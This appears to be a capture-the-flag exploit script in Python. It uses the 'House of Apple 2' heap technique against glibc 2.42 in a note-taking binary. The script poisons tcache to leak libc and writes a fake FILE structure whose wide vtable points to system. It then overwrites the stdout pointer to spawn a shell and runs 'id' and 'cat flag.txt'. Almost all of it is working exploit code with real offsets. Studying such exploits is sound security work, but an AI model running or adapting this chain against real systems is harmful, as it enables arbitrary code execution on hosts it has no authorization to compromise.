#!/usr/bin/env python3
"""House of Apple 2 test with correct glibc 2.42 offsets."""
import sys, re
sys.path.insert(0,'.')
from exp_framework import Conn, p64, u64

SZ1 = 1024
CH1 = 0x410
SZ2 = 32
STDOUT_OFF = 0x2355c0
SYSTEM_OFF = 0x5c4c0
WFILE_JUMPS = 0x233228

def content(r):
    i = r.find(b'Content: ')
    if i < 0: return b''
    j = r.find(b'\n\n1. Add note', i)
    if j < 0: j = r.find(b'\n1. Add note', i)
    return r[i+9:j] if j > 0 else r[i+9:]

def run(cmd=b'  sh', trigger=b'5\n'):
    c = Conn()
    # --- Stage 1: leak libc via size-32 poison to 0x404070 ---
    c.add(0, SZ2, b'A'*SZ2); c.add(1, SZ2, b'B'*SZ2)
    c.delete(0); c.delete(1)
    d0 = content(c.show(0)); d1 = content(c.show(1))
    m0 = u64(d0); key = u64(d0, 8); m1 = u64(d1)
    c0 = m1 ^ m0; c1 = c0 + 0x20
    hi = m0 if (c1 >> 12) == m0 else m0 + 1
    c.edit(1, p64(hi ^ 0x404070) + p64(key))
    c.add(2, SZ2, b'Z'*SZ2)
    c.add(3, SZ2, b'\x00'*8)
    P = u64(content(c.show(3)), 16)
    base = P - STDOUT_OFF
    print(f'[+] base={base:#x} stdout={P:#x}')
    assert base & 0xfff == 0

    # --- Stage 2: big chunk for fake FILE ---
    c.add(4, SZ1, b'C'*SZ1); c.add(5, SZ1, b'D'*SZ1)
    c.delete(4); c.delete(5)
    e0 = content(c.show(4)); e1 = content(c.show(5))
    n0 = u64(e0); k2 = u64(e0, 8); n1 = u64(e1)
    c2 = n1 ^ n0; c3 = c2 + CH1
    hi2 = n0 if (c3 >> 12) == n0 else n0 + 1
    print(f'[+] fake FILE addr = c3 = {c3:#x}, hi2={hi2:#x}')
    # normal allocation: add(6) -> c3, add(7) -> c2
    c.add(6, SZ1, b'Z'*SZ1)
    c.add(7, SZ1, b'Z'*SZ1)
    fake = c3

    # Build fake FILE (glibc 2.42 offsets verified from disassembly)
    f = bytearray(0x100)
    f[0x00:0x08] = cmd.ljust(8, b'\x00')       # _flags = command string
    f[0x20:0x28] = p64(0)                       # _IO_write_base
    f[0x28:0x30] = p64(1)                       # _IO_write_ptr
    f[0x38:0x40] = p64(0)                       # _IO_buf_base
    f[0x40:0x48] = p64(0)                       # _IO_buf_end
    f[0x70:0x74] = p64(1)[:4]                   # _fileno = 1
    f[0x78:0x80] = p64(0xffffffffffffffff)      # _old_offset = -1
    f[0x88:0x90] = p64(fake + 0x10)             # _lock -> zeroed memory in fake FILE
    f[0xa0:0xa8] = p64(fake - 0x10)             # _wide_data
    f[0xc0:0xc8] = p64(0)                       # _mode
    f[0xd8:0xe0] = p64(base + WFILE_JUMPS - 0x20)  # vtable shifted
    # wide_data at fake-0x10:
    #   wide->_IO_buf_base (0x30) -> fake+0x20 = 0
    f[0x20:0x28] = p64(0)
    #   wide->_wide_vtable (0xe0) -> fake+0xd0 = fake
    f[0xd0:0xd8] = p64(fake)
    # fake vtable at fake: system at +0x68
    f[0x68:0x70] = p64(base + SYSTEM_OFF)
    c.edit(6, bytes(f).ljust(SZ1, b'\x00'))
    print('[+] fake FILE written')

    # --- Stage 3: poison size-32 bin to 0x404080, point stdout at fake FILE ---
    # reuse indices 0,1 for new allocs
    c.add(0, SZ2, b'E'*SZ2); c.add(1, SZ2, b'F'*SZ2)
    c.delete(0); c.delete(1)
    g0 = content(c.show(0)); g1 = content(c.show(1))
    h0 = u64(g0); k3 = u64(g0, 8); h1 = u64(g1)
    d0 = h1 ^ h0; d1 = d0 + 0x20
    hi3 = h0 if (d1 >> 12) == h0 else h0 + 1
    c.edit(1, p64(hi3 ^ 0x404080) + p64(k3))
    c.add(2, SZ2, b'G'*SZ2)
    r = c.add(3, SZ2, p64(fake))   # writes fake ptr to 0x404080
    print('[+] stdout pointer overwritten. resp:', repr(r[:120]))
    c.s.settimeout(2)
    try:
        out = c.s.recv(65536)
        print('[+] trigger out:', repr(out[:300]))
    except Exception as e:
        print('[+] trigger timeout')
    c.send(b'echo PWNED_MARKER; id; cat flag.txt /flag /flag.txt 2>/dev/null\n')
    c.s.settimeout(2)
    try:
        out2 = c.s.recv(65536)
        print('[+] shell out:', repr(out2[:500]))
    except Exception as e:
        print('[+] shell timeout')
    c.s.close()

if __name__ == '__main__':
    run()
